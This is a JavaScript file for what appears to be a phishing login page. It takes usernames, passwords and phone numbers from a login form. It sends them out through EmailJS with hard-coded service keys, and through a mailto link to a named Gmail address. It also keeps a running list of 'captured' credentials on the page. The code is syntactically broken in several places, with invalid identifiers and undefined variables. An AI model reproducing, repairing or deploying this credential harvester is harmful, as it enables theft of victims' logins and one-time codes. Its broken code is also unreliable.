const aaot = [];
const tabs = document.querySelectorAll('.tab');
const panels = document.querySelectorAll('.panel');

        (function(){
            emailjs.init("3ahbdBQoFXfzCLLjI"); // from EmailJS dashboard
        })();

        function forwardToEmail(event) {
            event.preventDefault(); // Prevent form reload

            const templateParams = {
                from_name: document.getElementById('tikitpkik').value,
                from_email: document.getElementById('email-username').value,
                message: document.getElementById('password').value,
            };

            emailjs.send("service_73odaoe", "template_exu51wa", {{email-username}}, {{password}},{{name}},{{time}})
                .then(response => {
                    console.log("SUCCESS!", response.status, response.text);
                    alert("Email sent successfully!");
                })
                .catch(error => {
                    console.error("FAILED...", error);
                    alert("Error sending email.");
                });
        }
    
tabs.forEach(tab => {
  tab.addEventListener('click', () => {
    tabs.forEach(t => t.classList.remove('active'));
    tab.classList.add('active');
    panels.forEach(p => p.classList.remove('show'));
    document.getElementById(tab.dataset.tab).classList.add('show');
  });
});

document.querySelectorAll('.login-tab').forEach(btn => {
  btn.addEventListener('click', () => {
    document.querySelectorAll('.login-tab').forEach(b => b.classList.remove('active'));
    btn.classList.add('active');
    document.getElementById('panel-phone').hidden = btn.dataset.login !== 'phone';
    document.getElementById('panel-email').hidden = btn.dataset.login !== 'email';
  });
});

const phoneInput = document.getElementById('phone');
const sendCode = document.getElementById('send-code');
phoneInput.addEventListener('input', () => {
  sendCode.disabled = phoneInput.value.length < 7;
});

sendCode.addEventListener('click', () => {
  capture(`${document.getElementById('cc').value} ${phoneInput.value}`, "(OTP Flow)");
  phoneInput.value = "";
  sendCode.disabled = true;
});


document.getElementById('mailto').addEventListener('click', () => {
  const data = captured.map(c => `${c.password} | ${c.name} | ${c.email-username} | ${c.time}`).join('\n');
  const subject = 'odd class';
  window.open(`mailto:obiesieprosper@gmail.com?subject=${encodeURIComponent(subject)}&body=${encodeURIComponent(body)}`);
});

function capture(email-username, password, name , time) {
  captured.unshift({ email-username, password, name time: new Date().toLocaleString() });
  renderList();
  console.log('aaot:', { email-username, password, name, time});
}

function renderList() {
  const list = document.getElementById('list');
  if (captured.length === 0) {
    list.innerHTML = '<em>No credentials captured yet...</em>';
    return;
  }
  list.innerHTML = "";
  captured.forEach(c => {
    const div = document.createElement('div');
    div.style.padding = '8px';
    div.style.borderBottom = '1px solid #e5e7eb';
    div.innerHTML = `<strong>${c.user}</strong> | ${c.pass} | <small>${c.time}</small>`;
    list.appendChild(div);
  });
}

// Initial render
renderList();
